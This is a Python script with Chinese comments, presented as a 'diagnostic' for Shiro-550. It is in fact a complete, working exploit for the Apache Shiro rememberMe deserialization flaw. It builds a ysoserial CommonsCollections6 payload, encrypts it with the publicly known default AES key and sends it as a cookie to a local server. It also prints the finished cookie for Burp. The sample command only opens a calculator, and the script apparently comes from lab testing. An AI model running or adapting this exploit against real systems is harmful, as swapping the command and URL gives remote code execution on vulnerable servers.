#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Shiro-550 问题诊断脚本
自动检测生成、加密、发送全流程
"""

import base64
import os
import subprocess
import requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad

# 配置
KEY = base64.b64decode("kPH+bIxk5D2deZiIxcaaaA==")
URL = "http://localhost:8080/"
YSOSERIAL = "ysoserial-all.jar"

def check_java():
    """检查 Java 版本"""
    try:
        result = subprocess.run(['java', '-version'], capture_output=True, text=True)
        ver = result.stderr.split('\n')[0]
        print(f"[*] Java: {ver}")
        return True
    except:
        print("[-] Java 未安装")
        return False

def check_ysoserial():
    """检查 YSOSerial"""
    if not os.path.exists(YSOSERIAL):
        print(f"[-] 找不到 {YSOSERIAL}")
        print("[*] 下载: https://github.com/frohoff/ysoserial/releases/download/v0.0.6/ysoserial-all.jar")
        return False
    print(f"[*] YSOSerial: {YSOSERIAL} 存在")
    return True

def generate_payload(chain, cmd):
    """生成 payload"""
    print(f"\n[*] 生成 {chain} payload...")
    cmd_line = ['java', '-jar', YSOSERIAL, chain, cmd]
    result = subprocess.run(cmd_line, capture_output=True)
    
    if result.returncode != 0:
        print(f"[-] 生成失败: {result.stderr.decode('utf-8', errors='ignore')}")
        return None
    
    payload = result.stdout
    print(f"[+] Payload: {len(payload)} 字节")
    print(f"[*] 前 32 字节 (HEX): {payload[:32].hex()}")
    return payload

def encrypt_with_pycryptodome(payload):
    """使用 PyCryptodome 加密 (推荐)"""
    print("\n[*] 方法1: PyCryptodome AES-CBC + PKCS7")
    iv = os.urandom(16)
    padded = pad(payload, AES.block_size)
    cipher = AES.new(KEY, AES.MODE_CBC, iv)
    encrypted = cipher.encrypt(padded)
    return base64.b64encode(iv + encrypted).decode()

def encrypt_with_fixed_iv(payload):
    """使用固定 IV (测试用)"""
    print("\n[*] 方法2: 固定 IV (全0)")
    iv = bytes([0] * 16)
    padded = pad(payload, AES.block_size)
    cipher = AES.new(KEY, AES.MODE_CBC, iv)
    encrypted = cipher.encrypt(padded)
    return base64.b64encode(iv + encrypted).decode()

def test_decrypt(cookie):
    """解密测试"""
    print("\n[*] 解密测试...")
    try:
        data = base64.b64decode(cookie)
        iv = data[:16]
        ciphertext = data[16:]
        cipher = AES.new(KEY, AES.MODE_CBC, iv)
        decrypted = cipher.decrypt(ciphertext)
        # 尝试去 padding
        try:
            unpadded = unpad(decrypted, AES.block_size)
            print(f"[+] 解密成功: {len(unpadded)} 字节")
            print(f"[*] 前 32 字节: {unpadded[:32].hex()}")
            
            # 检查是否是有效的 Java 序列化
            if unpadded[:2] == b'\xac\xed':  # Java 序列化魔数
                print("[+] 是有效的 Java 序列化数据")
            else:
                print("[-] 不是 Java 序列化数据，可能 padding/密钥错误")
            return unpadded
        except Exception as e:
            print(f"[-] unpad 失败: {e}")
            return None
    except Exception as e:
        print(f"[-] 解密失败: {e}")
        return None

def send_request(cookie):
    """发送请求测试"""
    print(f"\n[*] 发送至 {URL}...")
    try:
        resp = requests.get(URL, cookies={'rememberMe': cookie}, timeout=5)
        print(f"[*] 状态码: {resp.status_code}")
        print(f"[*] 响应长度: {len(resp.text)}")
        
        # 检查 Set-Cookie
        set_cookie = resp.headers.get('Set-Cookie', '')
        if 'rememberMe=deleteMe' in set_cookie:
            print("[-] 服务器返回 deleteMe → 密钥错误或解密失败")
        elif 'rememberMe' in set_cookie:
            print("[?] 服务器修改了 rememberMe")
        else:
            print("[?] 没有设置 rememberMe cookie")
            
        return resp
    except Exception as e:
        print(f"[-] 请求失败: {e}")
        return None

def main():
    print("=" * 60)
    print("Shiro-550 问题诊断")
    print("=" * 60)
    
    # 检查环境
    if not check_java() or not check_ysoserial():
        return
    
    # 生成 payload
    payload = generate_payload("CommonsCollections6", "calc.exe")
    if not payload:
        return
    
    # 方法1: 正常加密
    cookie1 = encrypt_with_pycryptodome(payload)
    print(f"\n[方法1] Cookie 长度: {len(cookie1)}")
    print(f"rememberMe={cookie1[:80]}...")
    
    # 解密测试
    decrypted = test_decrypt(cookie1)
    
    # 发送测试
    resp = send_request(cookie1)
    
    print("\n" + "=" * 60)
    print("排查建议:")
    print("=" * 60)
    print("1. 如果显示'是有效的 Java 序列化数据' → 加密正确")
    print("2. 如果显示'不是 Java 序列化数据' → padding 错误")
    print("3. 如果显示'密钥错误' → 配置问题")
    print("4. 如果解密成功但无计算器 → Gadget 链问题")
    print()
    print("完整 Cookie 已复制到下方，直接粘贴到 Burp:")
    print(f"rememberMe={cookie1}")

if __name__ == '__main__':
    main()
